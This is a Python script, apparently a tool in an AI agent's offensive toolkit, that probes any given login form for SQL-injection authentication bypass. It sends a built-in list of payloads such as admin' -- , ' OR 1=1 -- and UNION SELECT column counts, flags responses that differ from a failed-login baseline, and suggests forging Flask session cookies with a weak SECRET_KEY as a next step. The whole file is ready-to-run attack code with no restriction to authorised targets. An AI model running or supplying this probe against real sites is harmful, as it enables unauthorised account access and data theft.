#!/usr/bin/env python3
"""Generic login-form SQL-injection probe (offline, HTTP only).

Purpose: when /login returns 500 or a login form is present, test input-based
authentication bypass BEFORE assuming the login is broken or brute-forcing a
Flask secret.  It tries common boolean/comment payloads and UNION column counts
1..N, in form-urlencoded and JSON bodies, and reports responses that differ from
the wrong-credential baseline (status / Location / Set-Cookie / length).

Never prints response bodies or cookie values.

Usage:
  python3 /opt/agent/bin/mech/login_sqli_probe.py --base http://10.0.0.1:80
  python3 /opt/agent/bin/mech/login_sqli_probe.py --base http://host --path /login \
      --user-field username --pass-field password --columns-max 10
"""
from __future__ import annotations

import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_OPENER = urllib.request.build_opener(_NoRedirect)


def http_post(url: str, body: bytes, content_type: str, timeout: float):
    req = urllib.request.Request(
        url,
        data=body,
        method="POST",
        headers={
            "Content-Type": content_type,
            "User-Agent": "Mozilla/5.0",
            "Accept": "*/*",
        },
    )
    try:
        with _OPENER.open(req, timeout=timeout) as r:
            data = r.read(4000)
            return r.status, dict(r.headers), data
    except urllib.error.HTTPError as e:
        data = e.read(4000) if hasattr(e, "read") else b""
        return e.code, dict(e.headers or {}), data
    except Exception as exc:
        return 0, {"X-Error": type(exc).__name__}, str(exc).encode()


def detect_fields(base: str, path: str, timeout: float) -> tuple[str, str]:
    """Best-effort HTML form field detection; defaults username/password."""
    try:
        req = urllib.request.Request(base + path, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            html = r.read(50000).decode("utf-8", "ignore")
    except Exception:
        return "username", "password"
    names = re.findall(r'<input[^>]+name=["\']([^"\']+)["\']', html, re.I)
    uname = ""
    passwd = ""
    for n in names:
        low = n.lower()
        if not uname and any(k in low for k in ("user", "login", "email", "account", "name")):
            uname = n
        if not passwd and any(k in low for k in ("pass", "pwd")):
            passwd = n
    return uname or "username", passwd or "password"


def sig(status: int, headers: dict, body: bytes):
    low = {str(k).lower(): str(v) for k, v in headers.items()}
    location = low.get("location", "")
    cookie = low.get("set-cookie", "")
    # Cookie names only, no values.
    cnames = sorted(set(re.findall(r"([A-Za-z0-9_.-]+)=", cookie)))
    return {
        "status": status,
        "location": location,
        "cookie_names": cnames,
        "len": len(body or b""),
    }


def is_hit(base: dict, cand: dict) -> tuple[bool, str]:
    if cand["status"] == 0:
        return False, ""
    if cand["status"] >= 500:
        return False, ""
    if cand["status"] not in (200, 201, 301, 302, 303):
        return False, ""
    reasons = []
    if cand["status"] != base["status"]:
        reasons.append(f"status {base['status']}->{cand['status']}")
    if cand["location"] and cand["location"] != base["location"]:
        reasons.append(f"location {cand['location'][:80]}")
    if cand["cookie_names"] != base["cookie_names"] and cand["cookie_names"]:
        reasons.append("Set-Cookie " + ",".join(cand["cookie_names"]))
    if base["len"] and abs(cand["len"] - base["len"]) > max(20, base["len"] * 0.15):
        reasons.append(f"len {base['len']}->{cand['len']}")
    # Only call it a hit when at least one of status/location/cookie changed, OR
    # a 2xx/3xx response differs materially in length from a 5xx baseline.
    if base["status"] >= 500 and 200 <= cand["status"] < 400:
        reasons.append("baseline was 5xx")
    strong = (
        cand["status"] != base["status"]
        or (cand["location"] and cand["location"] != base["location"])
        or (cand["cookie_names"] and cand["cookie_names"] != base["cookie_names"])
    )
    if strong and reasons:
        return True, "; ".join(reasons)
    return False, ""


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Probe a login form for SQL-injection auth bypass.")
    ap.add_argument("--base", required=True, help="e.g. http://10.0.0.1:80")
    ap.add_argument("--path", default="/login")
    ap.add_argument("--user-field", default="")
    ap.add_argument("--pass-field", default="")
    ap.add_argument("--columns-max", type=int, default=10)
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--json-mode", choices=["auto", "both", "form", "json"], default="both")
    a = ap.parse_args(argv)
    base_url = a.base.rstrip("/")
    url = base_url + "/" + a.path.lstrip("/")
    uf, pf = (a.user_field, a.pass_field)
    if not uf or not pf:
        du, dp = detect_fields(base_url, "/" + a.path.lstrip("/"), a.timeout)
        uf = uf or du
        pf = pf or dp
    print(f"url={url} user_field={uf} pass_field={pf}")

    def probe(uname: str, password: str, mode: str):
        if mode == "json":
            body = json.dumps({uf: uname, pf: password}).encode()
            ct = "application/json"
        else:
            body = urllib.parse.urlencode({uf: uname, pf: password}).encode()
            ct = "application/x-www-form-urlencoded"
        st, hd, rb = http_post(url, body, ct, a.timeout)
        return sig(st, hd, rb)

    modes = ["form", "json"] if a.json_mode == "both" else (["form"] if a.json_mode == "form" else (["json"] if a.json_mode == "json" else ["form", "json"]))
    baselines = {}
    for mode in modes:
        b = probe("nosuchuser_zz_" + "x" * 4, "wrongpass_zz", mode)
        baselines[mode] = b
        print(f"baseline[{mode}] status={b['status']} len={b['len']} loc={b['location'][:60]} cookies={b['cookie_names']}")

    payloads = [
        ("quote", "'"),
        ("admin_comment", "admin' -- "),
        ("admin_hash", "admin' #"),
        ("or_true_1", "' OR '1'='1' -- "),
        ("or_true_2", "' OR 1=1 -- "),
        ("or_true_3", "' OR 1=1#"),
        ("or_true_4", '" OR "1"="1" -- '),
    ]
    for n in range(1, max(1, a.columns_max) + 1):
        payloads.append((f"union_{n}", "' UNION SELECT " + ",".join(str(i) for i in range(1, n + 1)) + "-- "))
    for n in (1, 2, 3, 4, 5, 6, 8, 10):
        if n <= max(1, a.columns_max):
            payloads.append((f"union_null_{n}", "' UNION SELECT " + ",".join(["NULL"] * n) + "-- "))

    seen = set()
    hits = 0
    for mode in modes:
        for label, uname in payloads:
            if (mode, label) in seen:
                continue
            seen.add((mode, label))
            cand = probe(uname, "x", mode)
            ok, why = is_hit(baselines[mode], cand)
            if ok:
                hits += 1
                print(f"HIT[{mode}] {label}: payload={uname!r} status={cand['status']} len={cand['len']} loc={cand['location'][:80]} cookies={cand['cookie_names']} reason={why}")
                if hits >= 3:
                    print("stopping after 3 hits")
                    return 0
    if hits:
        return 0
    print("no login SQLi hit; next: try time-based payloads, alternate field names, or (if Flask session cookie) weak SECRET_KEY forge.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
